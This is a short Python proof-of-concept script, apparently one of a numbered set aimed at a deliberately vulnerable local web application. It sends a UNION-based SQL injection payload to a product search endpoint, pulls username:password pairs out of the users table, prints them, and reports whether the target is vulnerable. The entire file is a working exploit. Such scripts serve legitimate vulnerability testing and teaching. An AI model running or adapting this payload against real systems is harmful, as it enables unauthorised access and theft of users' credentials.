"""PoC V01 - SQL Injection (CWE-89). UNION-based credential extraction."""
import os
import sys
from urllib.parse import quote

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def run(base: str = BASE) -> bool:
    payload = "x%' UNION SELECT id, username || ':' || password, 0 FROM users -- "
    url = f"{base}/api/products/search?q={quote(payload)}"
    print(f"[V01] GET {url}")
    data = requests.get(url, timeout=5).json()
    creds = [r["name"] for r in data.get("results", []) if ":" in str(r["name"])]
    print(f"[V01] extracted credentials from users table: {creds}")
    ok = any("admin:" in c for c in creds)
    print(f"[V01] RESULT: {'VULNERABLE - data exfiltrated' if ok else 'not exploited'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
